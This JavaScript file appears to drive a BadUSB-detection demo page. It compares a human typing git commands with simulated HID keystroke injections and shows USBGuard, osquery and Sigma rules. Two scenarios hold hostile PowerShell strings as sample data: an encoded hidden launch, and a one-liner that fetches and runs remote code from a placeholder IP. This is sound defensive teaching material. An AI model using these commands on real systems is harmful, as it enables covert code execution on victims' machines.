const SCENARIOS = {
  human: {
    label: "BENIGN — Normal Human Typing",
    verdictClass: "verdict-benign",
    text: "git status && git add docs/notes.md && git commit -m update notes",
    ikdMs: 142.4,
    cadenceAnomaly: "0.08 (Normal)",
    intentScore: "0.00 (Safe)",
    entropy: "4.12",
    action: "ALLOW_HID_STREAM",
    stepDelay: 55
  },
  omg_fast: {
    label: "MALICIOUS_HID_INJECTION (machine_speed_badusb)",
    verdictClass: "verdict-malicious",
    text: "[WIN+R] powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
    ikdMs: 6.2,
    cadenceAnomaly: "0.96 (Robotic Burst)",
    intentScore: "0.80 (Encoded Shell)",
    entropy: "5.24",
    action: "SIMULATED_QUARANTINE: UNBIND_HID_INTERFACE + LOCK_SESSION",
    stepDelay: 8
  },
  omg_stealth: {
    label: "MALICIOUS_HID_INJECTION (stealth_paced_badusb)",
    verdictClass: "verdict-malicious",
    text: "[WIN+R] powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"IEX (irm 'http://192.0.2.10/a')\"",
    ikdMs: 110.5,
    cadenceAnomaly: "0.34 (Paced Evasion)",
    intentScore: "0.95 (High-Risk Intent)",
    entropy: "4.89",
    action: "SIMULATED_QUARANTINE: BLOCK_EXECUTION + FLAG_COMPOSITE_USB",
    stepDelay: 32
  }
};

const RULES = {
  usbguard: `# HIDGuard Lab — Enterprise USBGuard Policy\nallow with-interface equals { 09:00:00 }\nreject with-interface all-of { 03:01:01 02:*:* }\nreject with-interface all-of { 03:01:01 08:*:* }\nblock with-interface equals { 03:01:01 }`,
  osquery: `-- HIDGuard Lab — Enterprise osquery USB Audit\nSELECT usb_address, vendor, vendor_id, model, serial, class, removable\nFROM usb_devices\nWHERE class = '03'\n   OR (vendor_id IN ('0x0483', '0x16c0', '0x2341') AND removable = 1);`,
  sigma: `title: BadUSB or O.MG Cable Rapid HID Shell Execution\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  selection_shell:\n    Image|endswith: ['\\\\powershell.exe', '\\\\cmd.exe']\n    CommandLine|contains: ['WindowStyle Hidden', '-enc ', 'IEX']\nlevel: high`
};

let activeTimer = null;
const typedEl = document.getElementById("typed-output");
const statusEl = document.getElementById("stream-status");
const bannerEl = document.getElementById("verdict-banner");
const rulePreviewEl = document.getElementById("rule-preview");

function runScenario(mode) {
  const s = SCENARIOS[mode];
  if (!s) return;
  if (activeTimer) clearInterval(activeTimer);

  typedEl.textContent = "";
  statusEl.textContent = "STREAMING";
  bannerEl.className = "verdict-banner verdict-idle";
  bannerEl.textContent = "Analyzing HID Cadence + Intent...";

  let i = 0;
  activeTimer = setInterval(() => {
    typedEl.textContent += s.text.slice(i, i + 2);
    i += 2;
    if (i >= s.text.length) {
      clearInterval(activeTimer);
      statusEl.textContent = "COMPLETE";
      bannerEl.className = `verdict-banner ${s.verdictClass}`;
      bannerEl.textContent = s.label;
      document.getElementById("m-ikd").textContent = `${s.ikdMs} ms`;
      document.getElementById("m-cadence").textContent = s.cadenceAnomaly;
      document.getElementById("m-intent").textContent = s.intentScore;
      document.getElementById("m-entropy").textContent = s.entropy;
      document.getElementById("m-action").textContent = s.action;
    }
  }, s.stepDelay);
}

document.querySelectorAll("[data-mode]").forEach((btn) => {
  btn.addEventListener("click", () => runScenario(btn.dataset.mode));
});

function showRule(key) {
  rulePreviewEl.textContent = RULES[key] || "";
  document.querySelectorAll(".tab").forEach((t) => {
    t.classList.toggle("active", t.dataset.rule === key);
  });
}

document.querySelectorAll(".tab").forEach((tab) => {
  tab.addEventListener("click", () => showRule(tab.dataset.rule));
});

document.getElementById("copy-rule").addEventListener("click", async () => {
  if (navigator.clipboard) {
    await navigator.clipboard.writeText(rulePreviewEl.textContent);
  }
});

showRule("usbguard");
